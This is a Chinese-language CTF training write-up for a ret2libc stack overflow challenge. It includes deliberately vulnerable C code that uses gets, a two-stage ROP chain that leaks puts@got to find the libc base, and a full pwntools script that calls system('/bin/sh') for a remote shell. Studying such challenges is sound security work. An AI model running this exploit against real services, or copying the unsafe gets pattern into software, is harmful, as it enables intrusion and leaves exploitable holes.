## 02_ret2libc 栈溢出练习

### 题目定位

- **类型**：栈溢出 + ret2libc + 两阶段 ROP。
- **目标**：先泄露 libc 中某函数真实地址，计算 libc 基址；再构造 ROP 调用 `system("/bin/sh")`。

### 题目设定（抽象描述）

- 程序大致结构类似经典 CTF 题（如攻防世界 level3）：

```c
void vuln() {
    char buf[0x80];
    puts("Welcome to ret2libc!");
    gets(buf);
}

int main() {
    setbuf(stdin, NULL);
    setbuf(stdout, NULL);
    setbuf(stderr, NULL);
    vuln();
    return 0;
}
```

- 二进制特点：
  - 使用动态链接 glibc。
  - 存在可用的输出函数（如 `puts`）和 main/vuln 可回跳。
  - 有 `plt/got` 表。

- 保护信息（典型设置）：
  - Canary：**Disabled**
  - NX：**Enabled**
  - PIE：**Disabled**
  - ASLR：一般 **Enabled**（系统级）。

### 解题思路总览

1. 利用栈溢出覆盖返回地址，构造 **第一次 ROP 链**：
   - 调用 `puts(puts@got)`，泄露 `puts` 在 libc 中的真实地址。
   - 再跳回 `main` 或 `vuln`，以便进行第二次利用。
2. 收到泄露地址后，在本地用已知 libc 版本计算：
   - `libc_base = puts_addr - puts_offset`
   - `system_addr = libc_base + system_offset`
   - `binsh_addr = libc_base + binsh_offset`
3. 再构造 **第二次 ROP 链**：
   - 利用 `pop rdi ; ret` gadget 设置 `rdi = binsh_addr`。
   - 调用 `system(system_addr)`，拿到 shell。

### 关键细节

#### 1. 偏移 `offset_ret`

- 栈布局与前一题类似，常见：
  - `offset_ret = 0x80 + 8 = 0x88`。

#### 2. 找到必要符号和 gadget

- 用 `pwntools` ELF 辅助：

```python
elf = ELF('./pwn')
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main_addr = elf.symbols['main']
```

- 用 ROP 工具找 `pop rdi ; ret`：

```python
rop = ROP(elf)
pop_rdi_ret = rop.find_gadget(['pop rdi', 'ret']).address
```

#### 3. 第一次 ROP：泄露 libc 地址

第一次 payload 结构：

```text
payload1 = padding
         + p64(pop_rdi_ret)
         + p64(puts_got)     # rdi = puts@got
         + p64(puts_plt)     # 调用 puts(puts@got)，输出真实地址
         + p64(main_addr)    # 返回 main，方便第二次利用
```

执行顺序：

1. `ret` → `pop rdi ; ret`，设置 `rdi = puts_got`。
2. `ret` → `puts@plt`，输出 GOT 表中 `puts` 的真实地址。
3. 返回到 `main`，程序重新进入交互。

#### 4. 计算 libc 基址与关键地址

收到泄露的 `puts_addr` 后，有：

```text
libc_base  = puts_addr - puts_offset
system_addr = libc_base + system_offset
binsh_addr  = libc_base + binsh_offset
```

其中 `puts_offset/system_offset/binsh_offset` 来自对应 libc 版本的符号表（如 `libc.so.6` 配套文件）。

#### 5. 第二次 ROP：调用 system("/bin/sh")

第二次 payload 结构：

```text
payload2 = padding
         + p64(pop_rdi_ret)
         + p64(binsh_addr)
         + p64(system_addr)
```

控制流：

1. `ret` → `pop rdi ; ret`，设置 `rdi = binsh_addr`。
2. 再次 `ret` → 跳转到 `system_addr`，执行 `system("/bin/sh")`。

### pwntools 脚本骨架

```python
from pwn import *

context.binary = elf = ELF('./pwn')
libc = ELF('./libc.so.6')  # 远程给的 libc
context.arch = 'amd64'

def attack():
    # p = process('./pwn')
    # gdb.attach(p)
    p = remote('ip', port)

    offset_ret = 0x88
    pop_rdi_ret = ROP(elf).find_gadget(['pop rdi', 'ret']).address

    puts_plt = elf.plt['puts']
    puts_got = elf.got['puts']
    main_addr = elf.symbols['main']

    # 第一次：泄露 puts 地址
    payload  = b'A' * offset_ret
    payload += p64(pop_rdi_ret)
    payload += p64(puts_got)
    payload += p64(puts_plt)
    payload += p64(main_addr)

    p.sendlineafter(b'Welcome', payload)

    puts_addr = u64(p.recvline().strip().ljust(8, b'\x00'))

    # 计算 libc 相关地址
    libc_base   = puts_addr - libc.symbols['puts']
    system_addr = libc_base + libc.symbols['system']
    binsh_addr  = libc_base + next(libc.search(b'/bin/sh'))

    log.info(f'puts_addr   = {hex(puts_addr)}')
    log.info(f'libc_base   = {hex(libc_base)}')
    log.info(f'system_addr = {hex(system_addr)}')
    log.info(f'binsh_addr  = {hex(binsh_addr)}')

    # 第二次：system("/bin/sh")
    payload2  = b'A' * offset_ret
    payload2 += p64(pop_rdi_ret)
    payload2 += p64(binsh_addr)
    payload2 += p64(system_addr)

    p.sendlineafter(b'Welcome', payload2)
    p.interactive()

if __name__ == '__main__':
    attack()
```

### 总结要点

- 典型 **两阶段 ROP**：
  - 第一阶段泄露 libc 地址；
  - 第二阶段基于泄露结果构造最终攻击链。
- 关键结构：
  - 泄露：`pop rdi ; ret` → `puts@plt(puts@got)` → `main`。
  - 利用：`pop rdi ; ret` → `"/bin/sh"` → `system`。
- 这类题是从基础 ret2text 过渡到真实 ret2libc 思想的经典训练题型。

### 常见坑 / 细节补充

- **1. 接收泄露地址时的对齐问题**
  - `puts` 打印地址后，会附带换行等字符；
  - 使用 `u64(p.recvline().strip().ljust(8, b'\x00'))` 这种写法可以避免长度不足导致解析错误。

- **2. 栈 16 字节对齐**
  - 某些 libc 函数在进入时假设 `rsp` 按 16 字节对齐；
  - 如果调用 `system` 或其他函数时因为对齐问题崩溃，可以在 ROP 链中在 `pop rdi ; ret` 前插一个单独的 `ret`，手动对齐栈。

- **3. 多次发送 payload 时的交互细节**
  - 第一阶段 ROP 返回到 `main` 后，程序输出顺序可能变化：要根据真实程序的提示信息来写 `sendlineafter` 的匹配字符串；
  - 若读多了/少了行，第二次 payload 可能被错位读取，调试时建议开 `p.interactive()` 手工观察交互流程。

